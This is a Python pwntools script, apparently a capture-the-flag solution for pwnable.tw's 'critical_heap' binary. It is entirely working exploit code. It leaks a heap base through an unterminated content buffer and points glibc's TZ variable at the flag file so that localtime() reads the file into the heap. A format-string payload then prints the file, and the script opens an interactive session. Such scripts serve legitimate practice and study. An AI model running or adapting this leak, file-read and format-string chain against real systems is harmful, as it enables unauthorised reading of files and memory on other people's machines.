#!/usr/bin/env python3
from pwn import *
from sys import argv
from pathlib import Path
import re

context.arch = "amd64"
context.log_level = "debug" if args.DEBUG else "info"

ROOT = Path(__file__).resolve().parent
binary = ELF(str(ROOT / 'critical_heap'), checksec=False)
libc = ELF(str(ROOT / 'libc_64.so.6'), checksec=False)

HOST = args.HOST or "chall.pwnable.tw"
PORT = int(args.PORT or 10500)

def connect():
    if len(argv) >= 2 and argv[1] == "-r":
        return remote(HOST, PORT)
    # The bundled libc is the remote reference.  Do not force-preload it here:
    # some host loaders reject this old glibc before the binary reaches main.
    return process(binary.path, env={'LD_PRELOAD': 'libc_64.so.6'})


p = connect()


def choice(number):
    p.sendlineafter(b"Your choice :", str(number).encode())


def create(name, kind, content=None):
    choice(1)
    p.sendlineafter(b"Name of heap:", name)
    p.sendlineafter(b"Your choice :", str(kind).encode())
    if kind == 1:
        if content is None:
            content = b""
        p.sendafter(b"Content of heap :", content)


def show(index):
    choice(2)
    p.sendlineafter(b"Index of heap :", str(index).encode())
    # Consume the prompt's trailing space as well.  Leaving it buffered makes
    # the parser ambiguous.  Put the prompt back so the next top-level action
    # can consume it through the common choice() helper.
    prompt = b"Your choice : "
    output = p.recvuntil(prompt)
    p.unrecv(prompt)
    return output[:-len(prompt)]


def rename(index, name):
    choice(3)
    p.sendlineafter(b"Index of heap :", str(index).encode())
    p.sendafter(b"Name of heap:", name)


def play_system(index, action, *inputs):
    choice(4)
    p.sendlineafter(b"Index of heap :", str(index).encode())
    p.sendlineafter(b"Your choice :", str(action).encode())
    for prompt, value in inputs:
        p.sendlineafter(prompt, value)
    p.sendlineafter(b"Your choice :", b"5")


def play_normal(index, action, content=None):
    choice(4)
    p.sendlineafter(b"Index of heap :", str(index).encode())
    p.sendlineafter(b"Your choice :", str(action).encode())
    if content is not None:
        p.sendlineafter(b"Content :", content)
    p.sendlineafter(b"Your choice :", b"3")


def change_normal(index, content):
    choice(4)
    p.sendlineafter(b"Index of heap :", str(index).encode())
    p.sendlineafter(b"Your choice :", b"2")
    p.sendafter(b"Content :", content)
    output = p.recvuntil(b"Your choice : ")
    p.sendline(b"3")
    return output


def show_normal_output(index):
    choice(4)
    p.sendlineafter(b"Index of heap :", str(index).encode())
    p.sendlineafter(b"Your choice :", b"1")
    output = p.recvuntil(b"Your choice : ")
    p.sendline(b"3")
    return output


def delete(index):
    choice(5)
    p.sendlineafter(b"Index of heap :", str(index).encode())


def leak_heap():
    create(b"a" * 8, 1, b"b" * 0x28)
    show(0)
    create(b"a" * 8, 1, b"b" * 0x28)
    create(b"a" * 8, 1, b"b" * 0x28)
    change_normal(1, b"b" * 0x28)
    output = show(1)
    marker = output.find(b"Content : ")
    if marker < 0:
        log.error("heap leak output missing Content: %r", output)
        raise SystemExit(1)
    content = output[marker + len(b"Content : "):]
    # The pointer is printed as a C string from the struct.  Its first NUL
    # truncates the visible bytes, and the following menu newline must not be
    # included in the integer.
    leak_bytes = content[0x30:].split(b"\n", 1)[0].ljust(8, b"\0")
    if len(leak_bytes) != 8:
        log.error("short heap leak: %r", leak_bytes)
        raise SystemExit(1)
    leak = u64(leak_bytes)
    heap_base = leak - 0x50
    # The challenge uses a low 32-bit heap mapping.  Reject a false leak
    # before using it to form the TZ/file-read target.
    if heap_base < 0x400000 or heap_base > 0x10000000 or heap_base & 0xfff:
        raise RuntimeError(f"invalid heap leak: {leak:#x}")
    log.success("heap base: %#x", heap_base)
    return heap_base


def read_flag(heap_base):
    # Put the flag pathname in TZ.  glibc's tzset/localtime path reads the
    # file into heap memory, giving the format-string primitive a target.
    # Slots 0, 1 and 2 were used by the heap leak.
    create(b"abcd", 3)  # slot 3
    choice(4)
    p.sendlineafter(b"Index of heap :", b"3")
    p.sendlineafter(b"Your choice :", b"1")
    p.sendlineafter(b"Give me a name for the system heap :", b"TZ")
    p.sendlineafter(
        b"Give me a value for this name :",
        b"/home/critical_heap++/flag",
    )
    p.sendlineafter(b"Your choice :", b"5")

    # The next free slot is 4.  Creating a Clock heap calls localtime(), and
    # glibc 2.23's TZ handling loads the file named by TZ into the heap.
    create(b"ghij", 2)  # slot 4

    flag_addr = heap_base + 0x480
    choice(4)
    p.sendlineafter(b"Index of heap :", b"0")
    p.sendlineafter(b"Your choice :", b"2")
    # The Normal content read is exactly 0x28 bytes.  Put the target pointer
    # at the 13th variadic argument, matching the public exploit's layout.
    payload = (b"%x" * 12 + b"%s").ljust(0x20, b"\0") + p64(flag_addr)
    assert len(payload) == 0x28
    p.sendafter(b"Content :", payload)
    p.recvuntil(b"Your choice : ")
    # The submenu prompt was consumed above, so send the action directly.
    p.sendline(b"1")
    flag_output = p.recvuntil(b"Your choice : ")
    match = re.search(rb"FLAG\{[^}]+\}", flag_output)
    if match:
        log.success("read flag: %s", match.group().decode())
    else:
        log.warning("flag marker not found in output: %r", flag_output)
    p.sendline(b"3")
    log.info("requested flag output")
    p.interactive()


def exploit():
    heap_base = leak_heap()
    read_flag(heap_base)


if __name__ == "__main__":
    for attempt in range(5):
        try:
            exploit()
            break
        except (EOFError, RuntimeError) as exc:
            if attempt == 4:
                raise
            log.warning("attempt %d failed: %s; reconnecting", attempt + 1, exc)
            try:
                p.close()
            except Exception:
                pass
            p = connect()

